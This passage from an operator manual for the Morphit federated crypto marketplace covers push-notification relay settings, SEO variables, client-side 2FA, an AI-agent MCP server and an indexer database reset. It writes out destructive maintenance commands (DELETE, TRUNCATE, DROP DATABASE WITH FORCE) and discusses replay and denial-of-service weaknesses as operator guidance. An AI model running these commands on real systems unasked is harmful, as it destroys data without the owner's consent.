APNS) so they can contact you if your pushes start misbehaving.

If **any** of the three env vars is unset, the relay starts
with push disabled (`/v1/push/vapid-public-key` returns 503,
the client UI shows "Not supported on this device", and users
fall back to the in-tab channels).  This is the correct
behavior for operators who don't want to participate in Web
Push.

**Malformed key detection.**  A subtler failure mode is a
VAPID public key that is *set but invalid* — truncated on a
copy-paste, wrapped in quotes, or a stray newline.  Previously the
relay would serve whatever string it was given and the browser's
`pushManager.subscribe()` would reject it with an opaque
`applicationServerKey` error on the client, with nothing in the
relay log to point at the cause.  The relay now validates the key
at startup: it must be valid base64url decoding to exactly 65
bytes whose first byte is `0x04` (an uncompressed P-256 point).
If it fails that check the relay logs `vapid_public_key_invalid`
and starts with push **disabled** (same 503 behavior as unset),
rather than serving a key that can't work.  The env vars are also
trimmed of surrounding whitespace before use.  If push is
unexpectedly off after you set the keys, grep the relay log for
`vapid_public_key_invalid` and re-run `generate-vapid-keys.sh`.

### 42.3 Optional tuning knobs

| Variable | Default | What it does |
| --- | --- | --- |
| `MORPHIT_RELAY_PUSH_POLL_INTERVAL_MS` | `2000` | How often the worker drains the queue.  Lower = snappier deliveries, more DB load |
| `MORPHIT_RELAY_PUSH_BATCH_SIZE` | `50` | Max queue rows per tick.  Caps worst-case latency |
| `MORPHIT_RELAY_PUSH_MAX_AGE_SECONDS` | `3600` | Drop pushes older than this.  Stale notifications are worse than no notifications. Since v1.18.0 the record that stops a sent push being sent twice is kept at least this long (never under an hour), so raising it cannot bring duplicates back |
| `MORPHIT_RELAY_PUSH_MAX_CONSECUTIVE_FAILURES` | `5` | Delete a subscription after this many consecutive failed pushes (presumed dead browser) |
| `MORPHIT_RELAY_PUSH_REQUIRE_SIGNED` | `true` | When `true` (default), `/v1/push/subscribe` rejects requests without a valid posting-key signature. Set to `false` only during a brief frontend roll-forward window |

### 42.4 What the push-sender worker actually does

Every `MORPHIT_RELAY_PUSH_POLL_INTERVAL_MS` (default 2 s),
the worker starts one pass. Since v1.21.14 a pass does not wait
for the previous one: up to 32 rows are being sent at once across
passes (`PUSH_ROWS_IN_FLIGHT`), a later pass skips the rows an
earlier one still holds, and a row's devices are pushed side by
side. A push service that stalls (up to 15 s each) no longer
delays anyone else's notifications.

1. `SELECT … FROM push_pending WHERE sent_at IS NULL ORDER BY
   enqueued_at ASC LIMIT <batch_size>` — drain the oldest unsent
   rows.
2. For each row, drop if `event_at` is older than
   `MORPHIT_RELAY_PUSH_MAX_AGE_SECONDS` ago.
3. Join against `push_subscriptions` to find every subscribed
   device the target account has that has NOT opted out of the
   pending row's category (a device's
   `muted_categories` blocklist, driven by the per-category
   Settings toggle, now governs Web Push just as it already
   governed the in-page path; an empty blocklist = all on).
4. For each device, call `webpush.sendNotification()` — the
   library signs a VAPID JWT, encrypts the payload per
   RFC 8291 (E2E vs the push service), and POSTs to the push
   service.
5. On 2xx, mark `last_delivery_at = NOW()` and reset
   `consecutive_failures = 0`.
6. On 410 Gone or 404, the subscription is dead — delete it.
7. On transient failures (429, 5xx), increment
   `consecutive_failures`.  When it crosses
   `MORPHIT_RELAY_PUSH_MAX_CONSECUTIVE_FAILURES`, delete the
   subscription.
8. Always retire the `push_pending` row after fan-out by
   stamping `sent_at` — re-trying after a delivery attempt
   invites duplicates. The retired row stays as a tombstone, so a
   second enqueue of the same message (the durable path after the
   fast one) lands on a conflict instead of a second push.
   Tombstones are pruned after an hour (or
   `MORPHIT_RELAY_PUSH_MAX_AGE_SECONDS`, if longer); chat and order
   tombstones are kept at least 24 hours (v1.21.14), because the
   indexer's one-push-a-day-until-reply rule reads them.

Logs are emitted on every non-empty tick under
`relay-push-sender`.  Per-device push failures log status
codes only — never endpoint URLs or payload content (privacy
invariant).

### 42.5 Privacy and security model

- **Payload content is end-to-end encrypted.**  The web-push
  library encrypts every payload per RFC 8291 using the
  recipient's p256dh ephemeral public key and an auth secret;
  the push service sees ciphertext, not text.  An operator
  who controls the relay can see what they're enqueuing (the
  title and body are stored in `push_pending` before
  encryption), but the push service downstream cannot.

- **No subscriber IPs are stored.**  The subscribe endpoint
  is rate-limited by IP, but the IP never goes into the DB.

- **Subscription endpoint URLs reveal which push service
  the user's browser uses** (fcm.googleapis.com = Google;
  updates.push.services.mozilla.com = Mozilla;
  web.push.apple.com = Apple).  This is unavoidable for Web
  Push to function.  Privacy-preserving users can decline push (in-tab channels
  still work). The relay delivers only to the browser push
  services (`fcm.googleapis.com`, `*.push.services.mozilla.com`,
  `*.notify.windows.com`, `web.push.apple.com`,
  `*.push.apple.com`) plus any host you add in
  `MORPHIT_RELAY_PUSH_EXTRA_HOSTS`; any other endpoint is refused
  (`push_endpoint_not_allowed`), and at send time every address
  the name resolves to must be public.

- **What the relay stores per subscription:** the account, the
  push endpoint URL and its keys, one of the 10 supported UI
  locales and the muted categories. That links an account to a
  browser's push endpoint (and so to a browser vendor) in your
  database — data the chain does not have. No IP and no
  user-agent are stored.

- **Posting-key signature verification on subscribe.** As,
`/v1/push/subscribe` requires every request
  to carry a valid posting-key signature over the canonical
  message
  `morphit:push:subscribe:<account>:<sha256(endpoint)>:<timestamp>`.
  The signature is verified against the account's posting public
  key fetched from the chain.  ±5 minute timestamp skew is
  accepted.  Requests without a signature, or with an invalid
  signature, are rejected with HTTP 401.

  This closes the trade-off ("rate-limited-only auth").
  The flag `MORPHIT_RELAY_PUSH_REQUIRE_SIGNED=false` exists
  for the narrow case where you're rolling a new frontend out
  ahead of the relay and want to accept unsigned requests
  briefly; in normal operation, leave it `true`.

  Multi-key posting authorities are NOT fully supported — only
  the first listed key in the posting authority is accepted.
  This is documented because every Morphit user account is
  single-key in practice; if you operate a multisig posting
  authority, push subscribe will fail for you and we'll need
  a follow-on checkpoint.

- **End-to-end vs the push service, NOT vs the operator
  (DD-2 audit clarification).**  Payload encryption per RFC 8291
  protects the message body from Google FCM, Mozilla autopush,
  and Apple — they see ciphertext, not text.  The OPERATOR's
  relay, however, sees the localized `title` and `body` strings
  pass through the `push_pending` table before encryption.
  Everything that ends up in those fields is derived from
  PUBLIC chain events (sender names, ratings, order permlinks)
  that the operator could already observe by reading the chain,
  so the queued text adds nothing beyond chain visibility (the
  subscription row itself does, see above).  Chat
  *content* is never in any push payload — the indexer doesn't
  hold chat encryption keys.

- **Unsubscribe is signed + rate-limited
  (supersedes the older DD-4 audit
  clarification).**  `/v1/push/unsubscribe` requires the
  same posting-key signature as subscribe over the
  canonical message
  `morphit:push:unsubscribe:<account>:<sha256(endpoint)>:<timestamp>`,
  and the endpoint is per-IP rate-limited (20/hour, same
  shape as subscribe).  Previously, reasoning ("if we
  required sig-verify on unsubscribe, a user who locked
  their session couldn't stop notifications") is preserved
  by accepting unsigned unsubscribes in legacy-compat mode
  when `MORPHIT_RELAY_PUSH_REQUIRE_SIGNED=false` AND by
  the client falling back to unsigned when the session is
  locked (the browser-side `PushSubscription.unsubscribe()`
  already cuts off future deliveries; the relay-side
  delete is best-effort cleanup).  ACTION-binding in the
  canonical message prevents subscribe↔unsubscribe
  signature replay (verified by 5 scenarios in
  `apps/relay/scripts/canonical-message-cross-check-smoke.ts`).
  Real attack closed: an adversary with a DB-leaked
  (account, endpoint) list could older mass-fire
  unsubscribes and DoS notifications federation-wide.

- **Captured-signature replay window is bounded but non-zero
  (DD-7 audit clarification).**  The subscribe signature has
  a ±5 minute timestamp skew tolerance.  An adversary who
  captured a subscribe request from a user could replay it
  within 5 minutes.  Replay creates a subscription for the
  USER'S device (the endpoint is bound to that device by the
  push service), so the adversary can't divert push delivery
  to themselves.  The realized attack is "user unsubscribed
  but their device starts receiving notifications again until
  they unsubscribe a second time."  Nuisance, not security
  failure.  Mitigation cost (server-side nonce cache for 5
  minutes) outweighs the attack value.

### 42.6 Monitoring + troubleshooting

**Single-relay assumption (DD-10 audit clarification).**  The
push-sender worker does NOT use `SELECT … FOR UPDATE SKIP
LOCKED` when draining `push_pending`.  If two relay processes
ran against the same database — not the current Morphit topology
per ADR-0011 — both workers would SELECT the same rows and
double-deliver.  A future HA deployment would need to add row
locking; today's single-relay-per-instance pattern makes this a
non-issue.

**The worker is silent on a quiet queue.**  If no events are
enqueued, no logs.  The first sign of trouble is usually a
matrix-bot alert that `push_pending` row count is growing
unbounded (set up via the resource-monitor sidecar pattern in
§16.5).

**Common operator-side issues:**

- *Subscribe endpoint returns 503 push_disabled.*  Your VAPID
  env vars aren't all set.  Re-run the keygen and verify each
  line is present in your relay's env file.

- *Pushes are delivered but the user reports not seeing
  them.*  Three checks: (a) the user's browser has notification
  permission for your origin (`chrome://settings/content/notifications`,
  `about:preferences#privacy` etc); (b) the user has subscribed
  on the device that should receive (browsers don't share
  subscriptions across devices); (c) the user hasn't muted
  notifications via the in-app mute-for / quiet-hours controls.

- *Subscriptions table grows without bound.*  The auto-cleanup
  on 410 Gone handles browsers that gracefully unsubscribed,
  but stale rows can accumulate.  Periodically check
  `SELECT COUNT(*) FROM push_subscriptions WHERE last_delivery_at < NOW() - interval '90 days'`
  and consider pruning manually if the count grows large.

### 42.7 Rotating VAPID keys

Avoid this unless your private key is exposed.  Rotating the
public key invalidates every existing subscription on your
instance — users will need to re-subscribe.  Procedure:

1. Generate a new keypair via `scripts/generate-vapid-keys.sh`.
2. Post a notice to your community channel (Matrix, etc.):
   "Web Push subscriptions will reset on <date>; please re-enable
   in Settings if you use push."
3. Update your env file with the new values.
4. Restart the relay.
5. `TRUNCATE push_subscriptions;` — all rows are now bound to
   the old public key and won't work.
6. Users re-subscribe via the Settings UI.


## 43. SEO override env vars — homepage title/description/keywords + Twitter card

**Audience:** operators who want to override the bundled homepage SEO copy with
something tailored to their audience without forking the frontend.  All fields
are optional — leave any of them unset and the bundled svelte-i18n value (or no
emission, for the Twitter handle) is used.

The frontend reads these via `/v1/instance`, so changes propagate after the
indexer config is re-read (restart `morphit-indexer` after editing the env file).

> **Edit these from the TUI:** `morphit-ops edit → Branding & SEO` now
> edits these three SEO vars **and** the displayed-branding vars
> (`MORPHIT_INSTANCE_NAME`, `_TAGLINE`, `_CONTACT_URL`) in one section. Each
> field is keep-current: press **Enter** to leave it unchanged, type **`-`** to
> clear it, or type a new value (spaces are quoted for you, so a name like
> `Morphit NL` is written safely — unlike a raw hand-edit of a shell-sourced env
> file). This is the supported way to change the bold name on your directory
> card / browser title bar; see the note under §"Alt-network addresses" for
> how the own-card name propagates.

### Available env vars

**`MORPHIT_INSTANCE_SEO_TITLE`** — overrides the homepage `<title>` and
`<meta property="og:title">`.  Max 200 chars.  Operators with curated audiences
(e.g. a Persian-speaking community) can swap in language-specific or
audience-specific copy here.  When set, the override applies AS-IS — no `— InstanceName`
suffix is appended (you author the full title you want).

**`MORPHIT_INSTANCE_SEO_DESCRIPTION`** — overrides `<meta name="description">`
and `<meta property="og:description">`.  Max 500 chars; Google truncates after
about 155 chars in SERPs, so aim for ≤150.

**`MORPHIT_INSTANCE_SEO_KEYWORDS`** — overrides `<meta name="keywords">`.
Most modern crawlers ignore this, but Yandex, Baidu, and some federated
indexers still consume it.  Max 500 chars; comma-separated.

**`MORPHIT_INSTANCE_SEO_TWITTER_SITE`** — optional X / Twitter handle
for `<meta name="twitter:site">`.  When set (e.g. `@morphit`), Twitter cards
include "via @morphit" attribution.  When unset, the meta tag is omitted
entirely — the card still renders without it.  Format: must start with `@`,
1-15 alphanumeric/underscore chars (Twitter's handle limit).  Operators who
don't have or don't want an X presence simply leave this unconfigured.

### Example morphit.config.env block

```env
# Optional: override homepage SEO copy
MORPHIT_INSTANCE_SEO_TITLE="My Instance — privacy-first P2P crypto trading"
MORPHIT_INSTANCE_SEO_DESCRIPTION="Trade BTC, XMR, BLURT and more directly with people in your region. No KYC, non-custodial, federated."
MORPHIT_INSTANCE_SEO_KEYWORDS="p2p crypto, no kyc, bitcoin, monero, federated marketplace"
# Optional: X handle for Twitter Card attribution
MORPHIT_INSTANCE_SEO_TWITTER_SITE="@morphit"
```

Restart the indexer after editing, then verify via:

```bash
curl -sf https://yourinstance.example/v1/instance | jq '.seo'
```

## 44. User-side optional TOTP 2FA — operator-side notes

**TL;DR for operators: zero action required.** 2FA is a purely
client-side, opt-in feature. The Morphit web app offers it as an
option from Settings → Two-factor authentication. The TOTP secret
and backup-code hashes are stored inside the user's encrypted
keystore, alongside their identity. The indexer and relay are not
involved in the 2FA flow at any point.

### What you (the operator) should know

- **The user enrolls — not you.** There is no operator-side
  toggle to enable, disable, or require 2FA for users of your
  instance. Morphit users own their keys; we don't gate them.
- **There's no server-side state.** The relay holds no TOTP
  secrets, no backup codes, no 2FA enabled/disabled flag for
  any user. The encrypted keystore lives in the user's browser
  storage (or wherever they exported it).
- **Reports of "I lost my 2FA, can you reset it?" — you can't.**
  The correct response is: "I can't reset your 2FA because
  Morphit doesn't hold your keystore or your secrets. If you
  still have your 12-word seed phrase — or, if you signed in with
  an existing Blurt account, your Keyfile or your original Blurt
  key — you can sign out and re-import to recover. If you saved your 10 backup codes at
  enrollment, type one of those at the unlock screen instead
  of the 6-digit code. If you don't have either, the keystore
  isn't recoverable." This is documented in the user-facing
  FAQ (`totp_2fa_lost_authenticator`).
- **No support for "force 2FA before withdrawing $X" or
  similar paternalism.** ADR-0043 documents the rejection of
  this pattern: gating user funds on a second factor that the
  user can lose, on a non-custodial wallet, is contradictory.
- **No telemetry on enrollment.** The relay does not know which
  users on your instance have 2FA enabled. No metric is
  reported, no log line surfaces the fact. This is intentional.

### Recommending apps to users

Morphit's recommended-apps list ships in
`apps/web/src/lib/auth/recommendedAuthenticatorApps.ts` and is
surfaced to the user at enrollment time. It currently
recommends Aegis (Android), 2FAS (iOS + Android), and Ente Auth
(cross-platform). All three are open source.

The same file also explicitly tells users why Morphit does NOT
recommend Google Authenticator, Microsoft Authenticator, or
Authy. Operators who get pushback on this from a user who
prefers a closed-source authenticator can point them at
ADR-0043 §"Open-source-only recommended-app policy" or the FAQ
entry `totp_2fa_why_not_google_authenticator`. The user is
free to use any TOTP-compatible app — Morphit accepts the
standard otpauth:// URI — but Morphit will only recommend
open-source options.

### If a user reports "the TOTP code never works"

Almost always device clock drift. TOTP requires the user's
device clock to be within 90 seconds of NTP-correct time
(Morphit's TOTP verifier accepts ±1 step on either side of
the current 30-second window, so up to ±90s drift). On
desktops, this is almost never an issue. On phones with
buggy NTP sync, it can be — direct the user to enable
automatic date/time in their system settings.

### Source pointers

- ADR-0043 — design rationale
- `apps/web/src/lib/auth/totp.ts` — RFC 6238 implementation
- `apps/web/src/lib/crypto/keystoreTotp.ts` — unlock-time gate
- `apps/web/src/lib/crypto/keystoreTotpEnroll.ts` — enrollment
- `apps/web/src/routes/[lang]/settings/security/2fa/+page.svelte`
  — user-facing UI

## 45. MCP server — AI agent surface

The Morphit MCP server (`apps/mcp-server`) exposes this instance's
federated orderbook to MCP-compatible AI agents — Claude Desktop,
Cursor, Cline, Continue, Windsurf, Zed, and any local LLM stack
built on `@modelcontextprotocol/sdk`.  Five read-only tools:

| Tool                          | What it does                                                       |
| :---------------------------- | :----------------------------------------------------------------- |
| `morphit_search_orders`       | Search the live P2P orderbook for trades (filter by asset, side, fiat, region). |
| `morphit_list_instances`      | Federation directory — the known Morphit instances and their URLs.  |
| `morphit_list_payment_methods`| The payment-method slugs the configured instance accepts.           |
| `morphit_get_listing`         | Fetch one listing in full detail by `(account, permlink)`.          |
| `morphit_describe`            | A structured, current description of Morphit — what it is, how it works. |

### Why operators are encouraged to enable this

AI agents are becoming the new search layer.  When a user asks
their LLM "where can I buy XMR with cash near me," an
MCP-connected agent can answer from your orderbook in real time
and hand them a deeplink to your frontend.  Your instance appears
in answers, not just in search-engine results.

Federation-wide effect: every Morphit instance running MCP
enlarges the shared AI-discoverable surface for the project.
Opting out shrinks it.

### Security posture

The MCP server holds **no keys, no privileges, no write paths**.
Tools return public orderbook data (the same data already served
at `/v1/orderbook` etc.) plus deeplinks back to your frontend.
The user's wallet still executes the actual trade — the agent is
strictly a discovery surface.

**Transport.** The service runs the Streamable-HTTP transport
(`MORPHIT_MCP_TRANSPORT=http`, set in the unit) in stateless,
JSON-response mode — no sessions, no long-lived SSE.  It binds `127.0.0.1:8124` by default and is **fail-closed**: it accepts
loopback or a private/bridge address — e.g. set
`MORPHIT_MCP_HTTP_HOST=<your Docker bridge gateway>` (`172.20.0.1` on the
shipped compose) in `/etc/morphit/mcp.env` so a
dockerized reverse proxy (BunkerWeb) can reach it across the Docker
bridge, exactly as you do for the indexer/relay listen host — but
refuses `0.0.0.0`/`::` or a public address unless you explicitly set
`MORPHIT_MCP_ALLOW_PUBLIC_BIND=1`.  Public exposure is meant to go
through the reverse proxy (below). The guided and Ansible installs do
set that flag and bind `0.0.0.0:8124`, with the firewall letting only
the BunkerWeb Docker network reach the port (see "Dockerized reverse
proxy" below).  (The
default Host allowlist auto-includes whatever address it binds, so a
bridge bind passes DNS-rebinding protection without extra config.)

**Defenses (all on by default, tunable in `/etc/morphit/mcp.env`).**
DNS-rebinding protection via a Host allowlist (`MORPHIT_MCP_ALLOWED_HOSTS`,
default the loopback Host values), enforced by both our own middleware
and the SDK transport; an Origin allowlist that **rejects any browser
`Origin` by default** (add trusted ones via `MORPHIT_MCP_ALLOWED_ORIGINS`);
a per-client token-bucket rate limit (`MORPHIT_MCP_RATE_LIMIT_PER_MIN`,
default 120/min); a hard request-body cap (`MORPHIT_MCP_MAX_BODY_BYTES`,
default 256 KiB); a connection ceiling (`MORPHIT_MCP_MAX_CONNECTIONS`,
default 64); and slowloris header/request timeouts.  Outbound fetches to
the instance API are SSRF-guarded (private hostnames/IPs refused,
body-capped, redirects rejected).  The unit adds a seccomp allowlist
(`SystemCallFilter=@system-service`), `ProtectSystem=strict`,
`ReadOnlyPaths`, an empty capability set, `UMask=0077`, and
`MemoryMax=256M`.

**Local agents** (Claude Desktop, Cline, Cursor, …) that spawn the
server themselves use stdio instead — set `MORPHIT_MCP_TRANSPORT=stdio`
(the source default) and point the client's `command` at the server.

### Resource cost

~30 MiB RAM at idle, negligible CPU.  The systemd unit
(`ops/systemd/morphit-mcp.service`) caps memory at 256 MiB and
task count at 128 — plenty of headroom for legitimate spikes.

### Setup

**On by default.** The Ansible playbook (the canonical installer)
deploys and enables MCP automatically on every node — you don't have
to do anything.  Because MCP is the most exposed surface, it runs
*isolated*: the role creates a low-privilege `morphit-mcp` user and
deploys a self-contained copy of the server to `/opt/morphit-mcp`
(via `ops/scripts/deploy-mcp.sh`, which vendors the two pure,
zero-dependency `@morphit/*` workspace packages so the directory needs
no reach back into `/opt/morphit`).  `ProtectSystem=strict` +
`ReadOnlyPaths` then lock it down so the MCP process **cannot read
your DB password or relay keys**.  Set `morphit_mcp_enabled: false` in
`group_vars/all.yml` to skip it, or toggle it any time at runtime with
`sudo morphit-ops mcp`.

If you installed by hand instead of via Ansible, create the service
user FIRST (so the deploy chowns the tree to it), then deploy and
enable the unit — order matters:

```
# 1. Isolated service group + user (nologin, home is the deploy dir):
sudo groupadd --system morphit-mcp 2>/dev/null || true
sudo useradd --system --gid morphit-mcp --no-create-home \
  --shell /usr/sbin/nologin --home-dir /opt/morphit-mcp morphit-mcp 2>/dev/null || true

# 2. Its directory, owned by the service user:
sudo mkdir -p /opt/morphit-mcp
sudo chown morphit-mcp:morphit-mcp /opt/morphit-mcp
sudo chmod 0750 /opt/morphit-mcp

# 3. Point the MCP at THIS node (else it defaults to morphit.io):
echo "MORPHIT_MCP_INSTANCE_URL=https://YOUR-DOMAIN" | sudo tee /etc/morphit/mcp.env >/dev/null
sudo chmod 0644 /etc/morphit/mcp.env

# 4. Deploy the self-contained tree (vendors deps, npm install, chowns):
sudo bash ops/scripts/deploy-mcp.sh "$PWD" /opt/morphit-mcp morphit-mcp

# 5. Install + enable the unit (it runs the HTTP transport automatically):
sudo cp ops/systemd/morphit-mcp.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-mcp.service
```

Verify it's listening — the unit sets `MORPHIT_MCP_TRANSPORT=http`, so it
stays up as a loopback HTTP service rather than exiting immediately as a
bare stdio process would:

```
curl http://127.0.0.1:8124/health     # → {"status":"ok","transport":"http"}
ss -ltnp | grep 8124                    # systemd-owned listener on loopback
sudo morphit-ops health                       # Services: mcp — running
```

> `morphit-ops upgrade` runs this same `/health` check for you after it
> redeploys and restarts the MCP — but it probes the **configured** bind
> read from `/etc/morphit/mcp.env` (`MORPHIT_MCP_HTTP_HOST`/`_PORT`), not a
> hard-coded loopback. The standard install (Ansible) binds `0.0.0.0:8124`
> behind the firewall, which the probe asks on `127.0.0.1:8124`; a hand-built
> dockerized-BunkerWeb host may bind the Docker bridge gateway (e.g.
> `172.20.0.1:8124`) instead, and the probe follows the service wherever it
> actually listens. A failed probe only prints a warning (the MCP is
> isolated, read-only, and non-critical — a miss never rolls back an otherwise
> good upgrade); it tells you to check `journalctl -u morphit-mcp` and confirm
> the bind in `mcp.env`.

The wizard (`morphit-ops init`, step 21) also sets
`MORPHIT_MCP_ADVERTISE=true` in your `morphit.config.env` so the
indexer advertises `mcp_url` for federation discovery.

If you skipped MCP at wizard time and want to enable it later:

```
# Flip the advertise flag in morphit.config.env:
sudo sed -i 's/^MORPHIT_MCP_ADVERTISE=false/MORPHIT_MCP_ADVERTISE=true/' \
  /etc/morphit/morphit.config.env

# Start the service:
sudo systemctl enable --now morphit-mcp.service

# Restart the indexer so /v1/instance starts advertising mcp_url:
sudo systemctl restart morphit-indexer.service
```

### Reverse proxy (public exposure)

**If you installed via the Ansible playbook, this is already done for
you** — the canonical dockerized-BunkerWeb stack now proxies `/mcp` to
the host MCP automatically (the `morphit` role binds the MCP so the
BunkerWeb frontend can reach it across the Docker bridge, the `bunkerweb`
role opens UFW for the MCP port to the `bunkerweb_net` CIDR only, and the
frontend nginx carries a `/mcp` location). The playbook also defaults
`morphit_mcp_advertise: true`, so `/v1/instance.mcp_url` advertises the
live `<origin>/mcp` for federation discovery. Set `morphit_mcp_enabled:
false` to skip the MCP, or `morphit_mcp_advertise: false` to run it
without announcing it.

If instead you front Morphit with your **own host nginx** (no BunkerWeb),
the shipped `ops/nginx/web.conf` already includes the equivalent `/mcp`
location (loopback upstream). And if you hand-roll a different proxy, add
a location block like:

```nginx
location /mcp/ {
    proxy_pass http://127.0.0.1:8124/;
    # Present the loopback Host upstream so the MCP's default
    # DNS-rebinding allowlist (127.0.0.1:8124) accepts it.  If you'd
    # rather forward your public Host, add it to MORPHIT_MCP_ALLOWED_HOSTS
    # in /etc/morphit/mcp.env instead.
    proxy_set_header Host 127.0.0.1:8124;
    # Real client IP for the MCP's per-client rate limiter: it reads
    # X-Real-IP first, then the RIGHTMOST X-Forwarded-For entry.
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    proxy_set_header X-Forwarded-Proto $scheme;
    # MCP responses can be long-running for federation queries.
    proxy_read_timeout 120s;
}
```

The indexer's `/v1/instance` response will then include
`mcp_url: "https://<your-origin>/mcp"` (built from
`MORPHIT_INDEXER_PUBLIC_ORIGIN` plus `/mcp`).  AI agent operators
discover this via the federation directory and configure their
clients accordingly.

**Dockerized reverse proxy (e.g. BunkerWeb).** If your proxy runs in a
container it can't reach the host's `127.0.0.1`. The standard install
(`morphit-ops install`, Ansible) handles this for you: it binds the MCP to
`0.0.0.0:8124` with `MORPHIT_MCP_ALLOW_PUBLIC_BIND=1` and lets only the
BunkerWeb network's CIDR through the firewall to that port, exactly as for
the relay and indexer. On a hand-built stack, bind the MCP to your Docker
bridge gateway instead (`docker network inspect <network>` shows it;
`172.20.0.1` on the shipped compose): on the server, set
`MORPHIT_MCP_HTTP_HOST=<gateway>` in `/etc/morphit/mcp.env`, point the
proxy at `http://<gateway>:8124/`, and verify with
`curl http://<gateway>:8124/health`.  No `MORPHIT_MCP_ALLOW_PUBLIC_BIND`
is needed there (the bridge gateway is a private address, not a public
bind), and the default Host allowlist already accepts the address it
binds.

### Disabling

The grandma-friendly switch (priority #3) is the `morphit-ops` menu:
run `sudo morphit-ops` on your server and choose **Check & operate → MCP server
(AI-agent discovery): turn on or off**, or go straight there with:

```
sudo morphit-ops mcp
```

It shows the current service state and offers to enable+start or
stop+disable the unit for you (sudo-aware — bare `systemctl` when run
as root, `sudo systemctl` otherwise), so you never have to remember
the exact unit name.  Disabling MCP never affects human traders — only
the AI-agent discovery surface goes dark; re-enable any time by
running it again.

If you prefer the raw systemctl path, there are two switches:

- **Stop advertising** (still serve to local clients):
  set `MORPHIT_MCP_ADVERTISE=false` in `morphit.config.env`,
  restart `morphit-indexer.service`.
- **Stop the service entirely**:
  `sudo systemctl disable --now morphit-mcp.service`
  (this is exactly what `morphit-ops mcp` runs for you).

### Source pointers

- `apps/mcp-server/README.md` — protocol overview, tool schemas
- `apps/mcp-server/src/tools/` — implementations
- `ops/systemd/morphit-mcp.service` — hardened systemd unit
- `apps/indexer/src/api/instance.ts` — `/v1/instance.mcp_url` field
- `packages/operator-config/src/index.ts` — `MORPHIT_MCP_ADVERTISE`
  allowlist entry

## 46. Resetting the indexer database (schema drift after an upgrade)

**You only need this if `morphit-ops doctor` reports a database-schema
problem, or the indexer logs errors about missing columns/tables right
after an upgrade.** On a healthy node you can ignore this section.

### Why this can happen

The database layout is a baseline file (`apps/indexer/src/db/schema.sql`)
plus numbered migrations (`apps/indexer/src/db/migrations.ts`, which the
indexer applies at start). Older releases edited the baseline *in place*
instead of adding a migration. Your database records that it already ran the
baseline once, so when an upgrade's baseline gained a new table or column
without a matching migration, the indexer does **not** re-run the baseline
on your existing database — and the newer code can end up
expecting structures the database doesn't have.

Two things now tell you when this is the case:

- **`morphit-ops upgrade`** prints a one-line reminder at the end when the
  upgrade you just applied crossed a schema change.
- **`morphit-ops doctor`** runs a read-only check and reports
  `Database schema (drift detected)` with the exact tables/columns that are
  missing. (Pass `--no-db` to skip this check, e.g. when Postgres is down.)

### Missing *indexes* — the drift with no symptom

As of v1.18.0 the same check also compares your **indexes** against the
shipped schema, and reports them the same way:

```
Database schema (drift detected)
  missing index(es): push_pending_account_source_trx_uidx
```

A missing index normally reads as "it'll just be slower". Not always. An
`INSERT … ON CONFLICT (cols) WHERE …` **requires** a matching unique index —
PostgreSQL raises `42P10`, *there is no unique or exclusion constraint
matching the ON CONFLICT specification*, rather than falling back to a slow
path. The push enqueues do exactly that, inside a `try`/`catch`, deliberately:
a notification problem must never take the chat message or the feedback entry
itself down with it.

So a database missing `push_pending_account_source_trx_uidx` delivers **no
chat, order-chat or feedback push notifications at all** — nothing is
inserted, so there is nothing for the sender to pick up. (Outbid notifications
from `featureBid` insert without an `ON CONFLICT` clause and keep working,
which makes the symptom *more* confusing, not less: push is evidently "working".)

There is no error page, no failing health check, and no degraded verdict. The
only trace is one log line per message:

```
# Run on: the indexer host (your Morphit VPS).
journalctl -u morphit-indexer | grep push_enqueue_failed
```

This is worth knowing about because a database can lose an index without
losing anything else: a dump restored with `--section=data`, a hand-repaired
table, a migration run that was interrupted between the table and its indexes.
Everything else about the database is fine.

**Fixing it does not need the full reset below.** Three commands on the running
node, in this order. First, remove any duplicates — keeping the earliest row of
each pair — because a unique index cannot be built over them:

```
# Run on: the indexer host (your Morphit VPS).
sudo -u postgres psql -d morphit_indexer -c \
  "DELETE FROM push_pending a USING push_pending b
    WHERE a.source_trx_id IS NOT NULL
      AND a.account = b.account
      AND a.source_trx_id = b.source_trx_id
      AND a.id > b.id;"
```

Second, drop whatever is left of the index. This matters: a
`CREATE UNIQUE INDEX CONCURRENTLY` that failed — on duplicates, say — leaves an
index of the right NAME behind, marked invalid. PostgreSQL will not use it for
`ON CONFLICT`, and `IF NOT EXISTS` would skip creating a good one because the
name is taken. Dropping first makes the next step start clean:

```
# Run on: the indexer host (your Morphit VPS).
sudo -u postgres psql -d morphit_indexer -c \
  "DROP INDEX CONCURRENTLY IF EXISTS push_pending_account_source_trx_uidx;"
```

Third, create it:

```
# Run on: the indexer host (your Morphit VPS), as a shell user with sudo.
sudo -u postgres psql -d morphit_indexer -c \
  "CREATE UNIQUE INDEX CONCURRENTLY push_pending_account_source_trx_uidx
     ON push_pending (account, source_trx_id)
     WHERE source_trx_id IS NOT NULL;"
```

(`CONCURRENTLY` so none of this locks the table; it can all be run while the
indexer is up. Substitute your own database name from
`MORPHIT_INDEXER_DATABASE_URL`. If your database runs in a Docker container,
run the same SQL inside it instead: `docker exec -i <container> psql -U <user>
-d <database> -c "…"`, with the user and database from that URL.) Then
confirm with `morphit-ops doctor` — you want `Database schema (matches this
version)`. Since v1.18.0 doctor counts an index only if PostgreSQL will
actually use it, so an invalid or non-unique leftover of this name is reported
as missing rather than passed as healthy.

If doctor reports missing *tables or columns* as well, the reset below is the
right move and recreates every index along with them.

### Why it's safe to fix by resetting

The indexer database is a **derived cache**, not a system of record. Every
order, feedback entry, and operator action lives on the Blurt chain; the
indexer just reads the chain and rebuilds its tables from it. Dropping and
recreating the database loses nothing permanent — the indexer re-derives
everything on its next sync. Your relay account and signing key are stored
separately and are **not** touched by any of this.

### The reset

All commands below run on your server.

1. **Stop the indexer and the relay.** The relay goes too: it must start
   again only after the indexer has started once on the new database.

   ```
   sudo systemctl stop morphit-indexer morphit-relay
   ```

2. **Drop and recreate its database.** Use the database name + owner from
   your `MORPHIT_INDEXER_DATABASE_URL` (in `/opt/morphit/morphit.env` or
   `/etc/morphit/indexer.env`; the indexer reads both, and the last one wins).
   If your URL is
   `postgresql://morphit_indexer:…@localhost/morphit_indexer`, the database is
   `morphit_indexer` and the owner is `morphit_indexer`:

   ```
   sudo -u postgres psql -c 'DROP DATABASE "morphit_indexer" WITH (FORCE);' -c 'CREATE DATABASE "morphit_indexer" OWNER "morphit_indexer";'
   ```

